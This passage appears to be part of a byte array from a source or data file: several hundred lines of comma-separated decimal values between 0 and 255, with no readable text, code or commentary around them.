  40, 225, 144, 76, 113, 94, 80, 76, 62, 2, 241, 103, 149, 210, 169, 218, 23, 231, 38, 128, 129, 153, 54, 214, 158, 36, 234, 150, 27, 184, 131, 
  223, 145, 19, 93, 18, 54, 120, 192, 243, 86, 91, 255, 37, 250, 145, 154, 210, 65, 37, 59, 138, 208, 45, 71, 136, 192, 210, 31, 162, 118, 101, 
  126, 141, 179, 95, 161, 234, 10, 200, 157, 56, 220, 202, 236, 12, 152, 169, 186, 172, 159, 178, 54, 71, 243, 181, 82, 123, 225, 25, 165, 224, 
  17, 89, 133, 118, 75, 51, 17, 24, 236, 63, 40, 57, 152, 127, 124, 104, 42, 186, 243, 196, 3, 156, 229, 63, 78, 174, 103, 234, 147, 127, 213, 
  188, 46, 138, 223, 118, 177, 74, 145, 37, 176, 40, 22, 190, 127, 98, 70, 58, 171, 12, 204, 49, 255, 31, 191, 209, 120, 93, 151, 102, 94, 104, 
  103, 253, 183, 19, 9, 7, 54, 43, 57, 87, 215, 122, 213, 193, 16, 158, 70, 161, 129, 17, 128, 89, 172, 75, 231, 19, 181, 106, 167, 95, 168, 
  28, 142, 12, 167, 14, 113, 49, 226, 9, 237, 243, 169, 89, 113, 17, 212, 19, 9, 207, 123, 137, 96, 227, 166, 178, 229, 235, 58, 76, 77, 247, 
  181, 116, 255, 34, 128, 185, 170, 55, 87, 45, 121, 37, 24, 142, 3, 229, 215, 54, 243, 21, 73, 236, 141, 112, 132, 198, 145, 36, 179, 149, 32, 
  249, 76, 205, 155, 77, 95, 19, 16, 117, 196, 123, 102, 151, 181, 213, 206, 15, 98, 0, 132, 212, 82, 7, 63, 37, 15, 255, 243, 164, 217, 23, 
  247, 144, 8, 130, 69, 189, 80, 139, 160, 6, 151, 195, 96, 174, 39, 252, 51, 241, 142, 218, 204, 72, 48, 126, 230, 130, 58, 129, 108, 231, 
  220, 184, 109, 236, 17, 4, 46, 141, 7, 45, 124, 188, 141, 206, 149, 155, 195, 93, 2, 164, 210, 8, 36, 241, 43, 227, 22, 255, 156, 231, 54, 
  238, 239, 176, 20, 114, 90, 149, 218, 19, 225, 150, 72, 43, 167, 228, 45, 226, 162, 89, 241, 249, 117, 73, 188, 189, 38, 250, 86, 177, 234, 
  31, 111, 133, 12, 247, 139, 34, 87, 53, 103, 67, 237, 25, 255, 254, 139, 232, 108, 79, 52, 154, 185, 135, 157, 24, 107, 177, 253, 187, 209, 
  224, 107, 249, 124, 77, 252, 88, 36, 67, 171, 171, 144, 65, 168, 4, 210, 180, 108, 204, 219, 179, 209, 81, 236, 85, 192, 230, 247, 66, 187, 
  32, 193, 110, 109, 215, 48, 45, 164, 225, 108, 251, 35, 19, 157, 133, 192, 23, 24, 38, 115, 158, 140, 0, 41, 212, 171, 70, 42, 137, 252, 80, 
  64, 141, 131, 2, 51, 168, 182, 67, 114, 244, 163, 14, 97, 199, 187, 2, 117, 219, 143, 25, 48, 146, 180, 26, 32, 153, 216, 108, 94, 198, 132, 
  5, 59, 144, 234, 22, 5, 167, 227, 120, 100, 173, 147, 106, 46, 231, 191, 109, 59, 148, 241, 5, 236, 212, 89, 235, 36, 172, 152, 192, 131, 34, 
  214, 61, 113, 36, 217, 235, 81, 140, 26, 182, 205, 155, 28, 199, 121, 233, 148, 253, 159, 24, 60, 138, 213, 118, 111, 206, 13, 5, 26, 43, 
  233, 116, 176, 33, 17, 146, 176, 191, 20, 209, 87, 247, 199, 55, 93, 176, 178, 115, 73, 154, 57, 79, 42, 186, 255, 115, 72, 213, 164, 199, 
  12, 252, 189, 71, 5, 49, 227, 161, 132, 17, 238, 98, 107, 242, 26, 108, 60, 61, 231, 53, 27, 100, 166, 33, 102, 207, 226, 100, 166, 193, 205, 
  221, 239, 108, 193, 124, 28, 241, 181, 20, 218, 26, 125, 100, 142, 45, 78, 211, 207, 192, 167, 212, 183, 181, 158, 148, 65, 207, 128, 155, 
  97, 2, 68, 81, 126, 154, 16, 120, 217, 201, 246, 255, 163, 229, 163, 203, 67, 115, 117, 77, 52, 8, 223, 201, 225, 40, 207, 52, 246, 89, 129, 
  10, 29, 30, 172, 74, 17, 240, 135, 20, 219, 51, 140, 202, 206, 211, 46, 109, 83, 53, 205, 94, 215, 114, 70, 228, 164, 224, 27, 45, 248, 84, 
  56, 102, 246, 71, 239, 130, 171, 142, 153, 215, 151, 221, 39, 151, 2, 187, 118, 28, 220, 33, 179, 29, 210, 196, 112, 209, 180, 63, 208, 162, 
  40, 252, 95, 186, 202, 139, 6, 140, 68, 64, 25, 133, 77, 189, 149, 118, 232, 169, 53, 80, 74, 154, 37, 110, 80, 140, 100, 230, 41, 211, 175, 
  170, 194, 189, 140, 24, 64, 58, 210, 85, 64, 183, 92, 155, 143, 17, 94, 41, 253, 249, 177, 116, 59, 250, 0, 44, 177, 38, 196, 171, 5, 115, 
  247, 184, 143, 228, 156, 96, 17, 80, 30, 236, 60, 151, 7, 86, 60, 59, 195, 203, 163, 152, 77, 174, 197, 73, 34, 18, 215, 243, 89, 178, 169, 
  147, 7, 62, 111, 184, 130, 176, 240, 23, 243, 4, 75, 104, 146, 132, 20, 166, 251, 239, 192, 161, 202, 33, 48, 181, 0, 253, 126, 55, 2, 1, 
  192, 109, 102, 227, 211, 197, 210, 12, 164, 63, 87, 218, 102, 98, 90, 249, 154, 62, 40, 244, 33, 251, 137, 108, 64, 162, 235, 223, 203, 150, 
  69, 155, 160, 146, 74, 242, 186, 212, 40, 73, 147, 208, 149, 11, 4, 4, 158, 150, 120, 239, 219, 55, 141, 223, 116, 239, 34, 248, 209, 203, 
  237, 106, 3, 114, 55, 139, 131, 11, 134, 129, 202, 195, 155, 46, 118, 233, 127, 142, 140, 188, 43, 235, 25, 170, 147, 36, 126, 125, 108, 233, 
  147, 1, 197, 204, 171, 87, 7, 254, 206, 227, 115, 103, 148, 243, 70, 250, 120, 105, 250, 13, 204, 37, 118, 206, 254, 241, 74, 161, 225, 29, 
  31, 155, 216, 52, 238, 47, 253, 255, 17, 154, 115, 186, 72, 195, 204, 190, 232, 177, 141, 207, 28, 238, 178, 42, 26, 146, 141, 9, 98, 90, 
  152, 234, 211, 95, 67, 89, 3, 221, 155, 67, 138, 213, 139, 187, 209, 110, 14, 58, 98, 25, 77, 8, 68, 85, 113, 131, 77, 9, 181, 99, 203, 189, 
  35, 89, 4, 73, 154, 105, 253, 92, 149, 194, 179, 37, 215, 59, 198, 251, 64, 34, 40, 142, 235, 108, 92, 161, 192, 7, 4, 153, 156, 217, 212, 
  87, 56, 182, 137, 254, 249, 112, 29, 213, 169, 63, 5, 106, 196, 111, 81, 193, 116, 83, 22, 85, 137, 245, 104, 125, 246, 170, 94, 23, 217, 
  123, 0, 168, 12, 143, 22, 231, 208, 12, 187, 85, 27, 182, 126, 182, 221, 179, 138, 130, 143, 181, 123, 210, 254, 151, 52, 138, 44, 193, 177, 
  203, 45, 75, 80, 30, 214, 114, 249, 208, 172, 180, 30, 92, 187, 45, 9, 114, 181, 245, 126, 41, 69, 226, 156, 175, 77, 188, 15, 232, 123, 60, 
  41, 182, 39, 99, 119, 110, 53, 34, 131, 104, 252, 243, 112, 166, 187, 68, 202, 166, 101, 52, 37, 0, 63, 118, 164, 113, 124, 174, 47, 192, 
  197, 23, 149, 190, 79, 91, 147, 128, 125, 59, 146, 151, 101, 193, 199, 151, 55, 78, 224, 9, 88, 211, 163, 11, 185, 125, 210, 55, 73, 112, 
  190, 113, 174, 107, 126, 131, 58, 247, 116, 251, 82, 81, 79, 111, 85, 10, 236, 153, 182, 83, 182, 172, 51, 4, 130, 44, 146, 230, 215, 158, 
  234, 140, 168, 136, 147, 110, 24, 16, 239, 19, 16, 230, 42, 41, 153, 107, 161, 133, 59, 47, 127, 161, 45, 99, 62, 191, 208, 165, 162, 222, 
  178, 84, 76, 70, 239, 122, 94, 178, 43, 66, 52, 202, 56, 165, 243, 26, 238, 79, 141, 84, 246, 62, 78, 219, 14, 51, 157, 65, 68, 191, 8, 45, 
  121, 252, 145, 5, 149, 89, 133, 163, 3, 43, 196, 191, 20, 172, 243, 47, 197, 177, 162, 72, 106, 205, 112, 71, 138, 10, 103, 219, 133, 2, 14, 
  25, 32, 141, 45, 239, 247, 64, 226, 215, 230, 12, 237, 206, 102, 148, 119, 135, 161, 170, 214, 224, 225, 23, 35, 176, 214, 116, 226, 233, 
  172, 33, 131, 163, 146, 213, 218, 39, 65, 71, 229, 111, 158, 183, 33, 171, 234, 36, 48, 115, 51, 160, 188, 187, 6, 112, 69, 107, 56, 44, 180, 
  81, 254, 62, 182, 22, 125, 99, 151, 99, 29, 198, 113, 35, 42, 29, 174, 34, 112, 149, 81, 65, 86, 89, 118, 117, 152, 106, 218, 247, 248, 48, 
  2, 200, 217, 189, 230, 48, 246, 208, 203, 24, 125, 11, 168, 133, 175, 253, 55, 119, 155, 190, 172, 43, 211, 138, 242, 147, 37, 66, 74, 114, 
  211, 80, 52, 124, 114, 190, 66, 130, 91, 134, 66, 27, 211, 14, 49, 89, 64, 199, 27, 150, 190, 89, 180, 178, 185, 90, 171, 38, 70, 118, 16, 3, 
  97, 248, 46, 233, 163, 105, 140, 175, 78, 101, 180, 96, 118, 242, 245, 228, 112, 225, 177, 237, 249, 197, 81, 20, 250, 205, 247, 212, 160, 
  231, 93, 88, 194, 1, 23, 225, 24, 195, 235, 83, 199, 194, 247, 18, 191, 54, 181, 117, 203, 40, 136, 183, 109, 72, 240, 133, 230, 200, 168, 
  217, 130, 70, 66, 117, 145, 147, 97, 167, 123, 90, 178, 222, 30, 111, 126, 238, 13, 92, 186, 159, 159, 200, 135, 252, 175, 84, 19, 159, 102, 
  169, 91, 224, 231, 96, 77, 187, 49, 69, 239, 199, 102, 44, 91, 224, 169, 187, 74, 175, 135, 79, 6, 214, 106, 214, 217, 161, 89, 33, 196, 86, 
  158, 194, 95, 178, 80, 229, 112, 109, 177, 178, 174, 155, 82, 244, 193, 54, 213, 238, 73, 150, 197, 86, 169, 238, 221, 7, 122, 73, 119, 245, 
  117, 225, 195, 39, 97, 22, 59, 114, 123, 79, 65, 136, 47, 65, 114, 83, 243, 234, 39, 118, 163, 189, 4, 11, 178, 201, 63, 80, 103, 32, 114, 
  241, 48, 236, 125, 45, 231, 249, 184, 184, 40, 57, 175, 22, 202, 75, 192, 154, 74, 115, 88, 222, 172, 249, 77, 153, 227, 251, 248, 119, 243, 
  126, 121, 121, 176, 35, 101, 127, 156, 32, 77, 249, 95, 151, 174, 101, 218, 160, 23, 58, 241, 21, 55, 104, 119, 8, 13, 182, 80, 21, 137, 211, 
  50, 46, 147, 250, 153, 63, 253, 77, 164, 51, 158, 150, 146, 33, 107, 0, 42, 20, 187, 179, 181, 165, 223, 179, 88, 81, 141, 177, 95, 19, 56, 
  217, 69, 6, 132, 62, 217, 189, 238, 30, 0, 103, 64, 77, 89, 155, 97, 243, 116, 145, 38, 131, 145, 139, 81, 195, 86, 15, 6, 252, 239, 125, 
  219, 55, 239, 221, 187, 254, 214, 65, 222, 210, 35, 68, 174, 247, 241, 239, 236, 99, 33, 180, 228, 240, 92, 35, 253, 206, 102, 20, 210, 2, 
  145, 203, 101, 133, 19, 84, 132, 38, 254, 9, 212, 17, 43, 62, 79, 49, 48, 68, 42, 121, 229, 98, 170, 237, 94, 69, 58, 21, 224, 234, 57, 113, 
  251, 148, 24, 179, 235, 56, 219, 139, 22, 107, 127, 252, 210, 168, 186, 218, 158, 9, 131, 6, 10, 222, 232, 81, 217, 242, 100, 40, 247, 112, 
  183, 209, 105, 79, 13, 253, 239, 105, 146, 32, 131, 88, 48, 60, 48, 122, 120, 116, 12, 21, 58, 34, 18, 74, 60, 49, 235, 238, 254, 121, 139, 
  207, 153, 196, 156, 141, 62, 62, 113, 219, 119, 219, 4, 237, 44, 97, 199, 41, 72, 229, 188, 145, 27, 56, 54, 179, 109, 91, 26, 125, 69, 82, 
  210, 64, 37, 234, 208, 80, 151, 175, 161, 170, 0, 57, 85, 104, 100, 68, 111, 46, 20, 47, 28, 34, 19, 77, 11, 24, 59, 110, 14, 78, 85, 25, 68, 
  56, 22, 109, 124, 44, 89, 23, 104, 113, 84, 77, 38, 120, 96, 32, 82, 118, 127, 121, 123, 26, 85, 78, 3, 81, 64, 211, 244, 7, 199, 228, 89, 
  215, 233, 240, 98, 130, 177, 58, 83, 32, 238, 119, 198, 229, 83, 213, 116, 140, 191, 67, 255, 232, 175, 227, 27, 214, 26, 186, 105, 60, 1, 
  190, 105, 200, 74, 249, 198, 10, 200, 167, 201, 37, 44, 117, 86, 218, 86, 153, 192, 156, 143, 56, 211, 153, 224, 59, 141, 183, 121, 45, 160, 
  210, 53, 240, 15, 244, 143, 119, 111, 23, 178, 79, 123, 254, 154, 10, 240, 56, 62, 105, 155, 88, 111, 186, 196, 220, 81, 14, 163, 127, 61, 
  103, 73, 82, 208, 111, 83, 104, 38, 99, 100, 168, 70, 107, 169, 44, 155, 27, 253, 251, 67, 248, 223, 134, 249, 179, 7, 216, 170, 37, 227, 
  183, 163, 115, 82, 52, 249, 104, 52, 225, 107, 195, 213, 16, 39, 217, 157, 139, 162, 55, 128, 146, 160, 119, 224, 191, 189, 194, 1, 221, 138, 
  79, 105, 252, 196, 144, 11, 162, 105, 75, 18, 43, 16, 21, 145, 143, 24, 235, 216, 52, 93, 4, 36, 86, 165, 79, 255, 133, 200, 102, 18, 153, 
  244, 213, 215, 137, 134, 131, 163, 171, 133, 41, 153, 31, 48, 242, 174, 118, 40, 172, 149, 23, 53, 132, 60, 120, 216, 113, 114, 158, 241, 
  140, 252, 10, 162, 50, 134, 216, 185, 180, 118, 179, 65, 252, 174, 155, 186, 167, 128, 33, 38, 115, 247, 137, 135, 75, 194, 117, 30, 54, 109, 
  95, 72, 135, 99, 197, 144, 99, 11, 4, 12, 198, 234, 13, 36, 207, 14, 194, 167, 173, 87, 157, 70, 13, 143, 205, 150, 168, 109, 222, 22, 233, 
  34, 53, 207, 4, 138, 137, 115, 158, 105, 101, 1, 251, 1, 110, 50, 166, 228, 19, 26, 208, 157, 150, 10, 227, 197, 200, 87, 77, 49, 253, 128, 
  1, 134, 240, 68, 248, 75, 156, 127, 72, 113, 126, 63, 151, 133, 177, 204, 138, 233, 227, 228, 107, 183, 218, 50, 87, 65, 14, 77, 91, 142, 
  204, 95, 60, 58, 19, 157, 33, 245, 13, 39, 174, 247, 116, 145, 221, 208, 14, 113, 71, 226, 209, 126, 14, 79, 146, 61, 26, 32, 171, 252, 207, 
  173, 112, 195, 170, 151, 165, 226, 243, 137, 221, 157, 141, 204, 116, 230, 101, 218, 122, 107, 110, 130, 104, 190, 216, 103, 169, 222, 16, 0, 
  123, 105, 135, 52, 105, 101, 114, 187, 246, 93, 138, 115, 109, 139, 129, 113, 239, 48, 180, 33, 63, 208, 198, 203, 109, 173, 101, 74, 210, 
  212, 64, 81, 78, 221, 226, 255, 116, 59, 5, 9, 176, 101, 98, 174, 51, 106, 194, 91, 234, 110, 238, 105, 187, 47, 236, 192, 122, 184, 161, 26, 
  90, 5, 205, 101, 127, 160, 66, 239, 38, 112, 237, 87, 179, 193, 38, 221, 188, 65, 30, 193, 117, 21, 62, 243, 60, 150, 146, 150, 218, 176, 69, 
  200, 162, 133, 26, 196, 244, 21, 38, 8, 54, 2, 218, 5, 181, 93, 212, 75, 219, 82, 27, 19, 56, 180, 192, 119, 183, 18, 140, 30, 214, 227, 47, 
  101, 223, 28, 129, 182, 24, 18, 236, 209, 71, 70, 141, 156, 119, 81, 96, 163, 187, 30, 18, 197, 28, 121, 188, 83, 169, 111, 73, 183, 253, 
  241, 11, 191, 199, 16, 15, 20, 128, 203, 120, 95, 77, 83, 159, 135, 98, 239, 56, 180, 44, 61, 229, 247, 113, 9, 107, 18, 40, 16, 238, 141, 
  143, 224, 224, 137, 121, 181, 107, 83, 252, 60, 14, 137, 171, 180, 46, 234, 68, 67, 8, 197, 239, 22, 226, 200, 182, 63, 247, 79, 120, 171, 
  75, 45, 189, 15, 129, 27, 186, 205, 236, 150, 163, 156, 127, 207, 173, 103, 134, 19, 99, 119, 155, 82, 227, 238, 62, 198, 64, 172, 59, 82, 
  202, 154, 113, 70, 9, 69, 189, 236, 247, 160, 223, 29, 65, 51, 150, 249, 203, 129, 233, 196, 7, 190, 198, 89, 237, 182, 91, 205, 186, 23, 
  195, 139, 44, 79, 135, 206, 154, 244, 249, 80, 72, 233, 207, 195, 235, 173, 246, 91, 237, 56, 174, 206, 111, 241, 42, 23, 240, 209, 42, 99, 
  217, 150, 210, 125, 112, 32, 54, 229, 47, 242, 227, 24, 243, 170, 219, 125, 51, 147, 110, 60, 249, 27, 141, 240, 57, 203, 196, 240, 149, 174, 
  67, 41, 246, 101, 159, 236, 76, 118, 233, 75, 153, 251, 169, 169, 152, 90, 127, 229, 235, 39, 77, 149, 170, 255, 67, 237, 74, 92, 33, 171, 
  196, 132, 104, 173, 99, 210, 31, 46, 197, 161, 237, 195, 75, 149, 253, 187, 7, 199, 195, 175, 72, 8, 171, 48, 160, 191, 79, 237, 182, 167, 
  35, 165, 84, 180, 106, 74, 195, 27, 212, 242, 6, 115, 174, 165, 34, 128, 180, 235, 158, 141, 135, 211, 117, 88, 128, 64, 87, 185, 171, 223, 
  14, 207, 229, 54, 14, 15, 204, 119, 173, 58, 228, 33, 35, 197, 117, 2, 129, 222, 206, 18, 52, 45, 214, 59, 136, 198, 251, 36, 155, 174, 29, 
  59, 158, 30, 49, 224, 246, 53, 216, 173, 58, 178, 212, 72, 225, 87, 138, 136, 0, 128, 29, 177, 13, 48, 164, 1, 207, 117, 21, 154, 118, 126, 
  182, 138, 9, 155, 19, 241, 1, 136, 119, 163, 214, 164, 88, 219, 51, 247, 246, 76, 48, 128, 206, 237, 165, 228, 29, 178, 75, 249, 242, 161, 
  151, 208, 226, 239, 54, 219, 97, 77, 96, 247, 71, 217, 17, 255, 205, 240, 60, 8, 212, 234, 243, 183, 190, 38, 146, 9, 77, 138, 208, 86, 4, 
  101, 254, 180, 244, 220, 206, 198, 134, 203, 157, 16, 188, 85, 82, 41, 174, 228, 154, 147, 99, 208, 186, 96, 161, 241, 190, 131, 136, 79, 83, 
  165, 173, 35, 231, 202, 96, 255, 202, 225, 113, 214, 151, 61, 97, 153, 86, 222, 149, 254, 193, 245, 79, 121, 140, 131, 12, 85, 188, 107, 7, 
  140, 173, 165, 87, 128, 198, 65, 47, 79, 34, 205, 107, 39, 135, 168, 222, 87, 180, 108, 63, 12, 155, 210, 34, 102, 146, 190, 246, 207, 210, 
  73, 127, 180, 86, 175, 91, 116, 128, 144, 155, 35, 229, 74, 66, 203, 165, 106, 24, 132, 77, 79, 124, 13, 12, 205, 200, 164, 186, 8, 64, 129, 
  241, 205, 83, 151, 250, 57, 195, 169, 247, 146, 176, 245, 134, 208, 58, 82, 126, 215, 58, 22, 42, 240, 160, 55, 84, 73, 199, 86, 177, 22, 
  108, 69, 216, 218, 95, 65, 247, 2, 53, 237, 242, 126, 190, 92, 227, 244, 54, 82, 1, 3, 44, 16, 16, 53, 85, 188, 99, 103, 157, 149, 234, 251, 
  23, 147, 5, 104, 195, 54, 237, 85, 223, 236, 211, 58, 200, 21, 113, 216, 239, 70, 173, 220, 155, 209, 228, 194, 206, 243, 80, 150, 34, 197, 
  71, 128, 68, 49, 103, 237, 192, 162, 232, 75, 51, 78, 244, 53, 135, 234, 222, 121, 251, 100, 124, 120, 92, 201, 212, 42, 94, 98, 113, 52, 10, 
  222, 134, 174, 229, 31, 189, 26, 164, 78, 48, 61, 21, 30, 67, 62, 65, 19, 242, 185, 98, 8, 251, 105, 19, 252, 8, 224, 75, 80, 121, 172, 192, 
  138, 33, 41, 3, 1, 164, 95, 77, 21, 235, 176, 220, 211, 205, 240, 218, 80, 165, 48, 237, 172, 214, 154, 124, 193, 172, 23, 70, 230, 94, 2, 
  100, 62, 199, 207, 116, 226, 14, 128, 232, 52, 233, 197, 94, 235, 124, 58, 8, 150, 188, 54, 112, 55, 2, 106, 159, 37, 6, 180, 128, 95, 134, 
  178, 21, 40, 233, 102, 183, 244, 137, 200, 85, 247, 154, 131, 36, 99, 213, 13, 15, 175, 63, 152, 49, 184, 6, 183, 208, 15, 45, 158, 103, 247, 
  138, 202, 248, 175, 181, 191, 128, 183, 80, 165, 151, 108, 252, 1, 240, 142, 78, 40, 75, 26, 44, 17, 166, 220, 251, 155, 20, 15, 238, 179, 
  239, 118, 69, 98, 88, 141, 69, 175, 148, 166, 22, 91, 157, 245, 37, 13, 108, 223, 163, 82, 1, 216, 236, 136, 44, 24, 73, 115, 215, 252, 106, 
  109, 250, 141, 59, 171, 94, 167, 81, 13, 208, 125, 70, 138, 33, 228, 166, 248, 86, 62, 234, 222, 114, 94, 4, 227, 246, 87, 229, 227, 188, 
  209, 219, 74, 53, 20, 252, 212, 117, 237, 143, 234, 110, 128, 36, 199, 204, 145, 89, 140, 127, 88, 139, 172, 180, 31, 37, 164, 203, 81, 214, 
  53, 170, 56, 122, 14, 224, 102, 83, 210, 150, 73, 170, 48, 135, 254, 73, 50, 248, 253, 173, 52, 134, 171, 78, 3, 231, 177, 10, 14, 133, 198, 
  39, 253, 94, 44, 29, 232, 250, 69, 223, 77, 4, 86, 251, 6, 174, 13, 212, 22, 253, 57, 249, 208, 175, 11, 147, 136, 195, 242, 70, 97, 67, 70, 
  156, 210, 118, 183, 57, 129, 128, 165, 59, 90, 202, 68, 168, 6, 69, 246, 219, 194, 213, 25, 34, 98, 15, 67, 217, 224, 174, 37, 210, 93, 167, 
  186, 136, 205, 12, 11, 71, 143, 106, 197, 121, 104, 127, 146, 69, 37, 43, 151, 218, 24, 155, 100, 109, 134, 99, 144, 48, 240, 51, 172, 230, 
  66, 129, 215, 78, 153, 20, 199, 21, 79, 147, 195, 250, 107, 83, 141, 204, 120, 69, 32, 63, 7, 32, 206, 240, 178, 193, 78, 38, 63, 106, 54, 
  240, 171, 193, 197, 196, 2, 217, 59, 172, 80, 150, 154, 178, 79, 34, 68, 207, 26, 244, 143, 103, 20, 199, 68, 12, 134, 24, 119, 254, 148, 
  111, 20, 3, 149, 69, 25, 156, 193, 166, 12, 249, 192, 10, 32, 245, 92, 27, 13, 24, 173, 44, 188, 48, 109, 218, 50, 184, 205, 138, 182, 76, 
  168, 120, 22, 227, 128, 225, 149, 97, 87, 251, 43, 120, 92, 53, 119, 227, 0, 219, 243, 28, 116, 13, 144, 41, 32, 66, 252, 123, 128, 187, 23, 
  16, 81, 108, 197, 113, 123, 45, 77, 161, 110, 75, 170, 14, 155, 167, 101, 209, 159, 112, 57, 177, 215, 130, 195, 134, 64, 174, 170, 244, 185, 
  94, 97, 19, 19, 73, 177, 142, 20, 198, 49, 42, 111, 246, 144, 126, 81, 110, 171, 220, 191, 36, 224, 107, 159, 233, 198, 192, 162, 221, 228, 
  94, 117, 229, 137, 138, 80, 26, 151, 19, 179, 82, 94, 179, 50, 85, 214, 98, 211, 241, 187, 191, 95, 95, 70, 10, 75, 23, 73, 104, 12, 10, 126, 
  60, 74, 108, 49, 63, 118, 56, 63, 79, 26, 23, 119, 12, 57, 23, 3, 60, 91, 52, 53, 78, 50, 6, 98, 105, 27, 44, 61, 87, 19, 42, 38, 44, 25, 
  236, 78, 231, 169, 153, 175, 237, 94, 226, 136, 211, 237, 125, 206, 239, 117, 153, 105, 169, 208, 121, 23, 55, 133, 126, 235, 52, 38, 238, 
  206, 17, 208, 135, 8, 236, 215, 49, 194, 183, 225, 39, 162, 118, 205, 167, 8, 148, 71, 19, 8, 31, 76, 228, 57, 116, 231, 6, 244, 25, 220, 
  251, 73, 236, 112, 114, 129, 132, 26, 37, 141, 168, 35, 227, 54, 53, 244, 67, 13, 34, 84, 159, 147, 154, 71, 121, 4, 156, 167, 190, 55, 183, 
  14, 75, 31, 135, 227, 238, 166, 53, 154, 216, 158, 33, 215, 134, 1, 31, 222, 253, 10, 83, 211, 233, 101, 20, 141, 41, 122, 49, 255, 112, 243, 
  77, 235, 46, 231, 140, 47, 42, 42, 241, 223, 158, 139, 122, 197, 126, 254, 154, 100, 197, 88, 183, 206, 93, 58, 211, 213, 4, 161, 65, 13, 
  254, 240, 209, 240, 100, 106, 90, 102, 215, 130, 16, 56, 178, 183, 81, 129, 232, 0, 148, 225, 17, 201, 242, 63, 65, 230, 210, 178, 8, 254, 
  71, 203, 35, 242, 13, 202, 47, 201, 137, 219, 252, 66, 124, 137, 29, 232, 243, 134, 100, 186, 219, 114, 234, 60, 104, 67, 227, 96, 207, 195, 
  102, 20, 143, 96, 170, 150, 154, 245, 146, 223, 75, 220, 75, 74, 75, 45, 154, 149, 224, 251, 29, 249, 113, 143, 68, 113, 240, 66, 172, 242, 
  17, 103, 116, 163, 39, 41, 133, 215, 193, 220, 237, 187, 215, 246, 50, 164, 132, 5, 70, 245, 138, 229, 226, 209, 100, 178, 244, 44, 204, 108, 
  94, 215, 30, 224, 6, 157, 100, 221, 220, 235, 92, 61, 108, 190, 118, 225, 104, 42, 29, 240, 62, 125, 165, 186, 47, 107, 225, 178, 74, 113, 
  181, 165, 187, 216, 123, 113, 48, 150, 115, 137, 226, 191, 35, 132, 111, 110, 59, 88, 55, 247, 98, 160, 138, 60, 208, 194, 108, 8, 154, 248, 
  84, 132, 121, 218, 164, 214, 224, 232, 156, 131, 247, 223, 123, 153, 195, 60, 14, 75, 11, 199, 17, 215, 159, 229, 177, 196, 54, 45, 41, 107, 
  227, 125, 229, 125, 64, 171, 138, 73, 92, 217, 231, 198, 175, 255, 98, 164, 135, 238, 39, 102, 34, 250, 44, 12, 75, 207, 127, 176, 228, 225, 
  44, 178, 152, 93, 52, 161, 30, 205, 171, 86, 235, 253, 143, 32, 163, 119, 161, 152, 222, 160, 158, 167, 233, 152, 193, 184, 74, 218, 243, 
  155, 125, 79, 106, 141, 246, 212, 124, 85, 209, 50, 55, 68, 95, 178, 45, 206, 150, 125, 248, 6, 166, 37, 146, 70, 38, 190, 139, 73, 135, 1, 
  58, 153, 124, 177, 248, 21, 198, 79, 194, 128, 138, 221, 101, 145, 158, 122, 73, 255, 151, 34, 217, 18, 63, 200, 171, 181, 43, 164, 48, 106, 
  206, 162, 207, 197, 241, 152, 85, 160, 253, 186, 225, 180, 73, 39, 9, 252, 48, 248, 148, 132, 40, 214, 147, 99, 152, 8, 73, 111, 200, 91, 84, 
  179, 111, 46, 189, 150, 41, 130, 191, 248, 224, 71, 230, 242, 239, 13, 20, 163, 45, 36, 210, 232, 238, 255, 54, 153, 208, 239, 242, 155, 219, 
  136, 106, 18, 248, 244, 18, 210, 131, 146, 22, 153, 251, 108, 196, 4, 97, 53, 177, 97, 160, 113, 163, 179, 123, 178, 182, 42, 188, 168, 71, 
  235, 2, 140, 95, 226, 18, 38, 117, 215, 114, 170, 29, 244, 142, 88, 220, 73, 70, 95, 207, 130, 176, 240, 161, 209, 194, 8, 232, 235, 19, 130, 
  25, 63, 119, 227, 150, 5, 196, 3, 45, 178, 225, 161, 178, 55, 5, 208, 235, 139, 123, 179, 140, 232, 136, 8, 216, 102, 152, 46, 214, 79, 130, 
  173, 84, 234, 215, 231, 22, 43, 75, 54, 25, 51, 19, 156, 108, 51, 12, 152, 133, 220, 100, 149, 222, 118, 132, 16, 233, 18, 242, 110, 167, 1, 
  78, 85, 203, 84, 29, 254, 226, 174, 243, 170, 140, 99, 49, 99, 252, 103, 160, 76, 232, 197, 118, 189, 231, 54, 39, 178, 94, 125, 245, 166, 
  111, 183, 70, 31, 100, 209, 58, 185, 23, 199, 174, 29, 15, 230, 185, 150, 187, 151, 131, 145, 118, 215, 74, 34, 251, 12, 190, 158, 143, 172, 
  27, 41, 7, 182, 31, 178, 35, 83, 211, 16, 43, 5, 240, 155, 37, 59, 206, 130, 85, 147, 165, 227, 243, 59, 156, 14, 200, 138, 60, 164, 143, 
  161, 179, 99, 223, 191, 60, 194, 44, 66, 213, 134, 125, 205, 240, 229, 114, 131, 108, 106, 207, 85, 19, 115, 221, 185, 181, 105, 20, 119, 
  199, 186, 36, 16, 23, 180, 211, 28, 195, 103, 129, 5, 231, 223, 165, 98, 163, 204, 133, 253, 169, 11, 77, 6, 47, 50, 6, 223, 99, 247, 70, 
  168, 203, 24, 253, 187, 121, 129, 192, 250, 201, 242, 34, 71, 100, 184, 124, 50, 230, 218, 219, 63, 134, 46, 47, 141, 195, 205, 43, 166, 106, 
  45, 254, 164, 199, 51, 211, 190, 0, 19, 224, 58, 8, 51, 240, 10, 151, 238, 218, 247, 248, 62, 149, 147, 5, 201, 198, 20, 241, 147, 202, 78, 
  77, 67, 185, 247, 206, 204, 50, 43, 50, 34, 6, 68, 56, 172, 88, 244, 75, 179, 144, 30, 192, 112, 81, 28, 100, 215, 52, 28, 15, 131, 188, 39, 
  217, 216, 129, 17, 133, 143, 80, 202, 218, 220, 43, 241, 200, 117, 219, 48, 74, 122, 52, 60, 22, 31, 200, 52, 183, 152, 126, 62, 216, 250, 
  242, 112, 162, 146, 60, 241, 115, 62, 147, 11, 144, 68, 135, 56, 102, 223, 145, 20, 35, 58, 154, 86, 205, 99, 201, 129, 149, 83, 70, 49, 112, 
  93, 61, 210, 31, 44, 15, 229, 185, 171, 137, 219, 166, 146, 14, 26, 117, 49, 86, 213, 240, 116, 99, 87, 203, 52, 14, 42, 172, 42, 229, 120, 
  220, 141, 129, 126, 14, 181, 220, 187, 90, 91, 156, 102, 79, 226, 210, 181, 234, 227, 46, 153, 180, 127, 131, 149, 223, 232, 150, 192, 137, 
  240, 82, 72, 51, 159, 138, 203, 27, 169, 134, 35, 42, 135, 225, 0, 199, 245, 106, 247, 67, 191, 59, 201, 161, 160, 48, 174, 188, 4, 57, 217, 
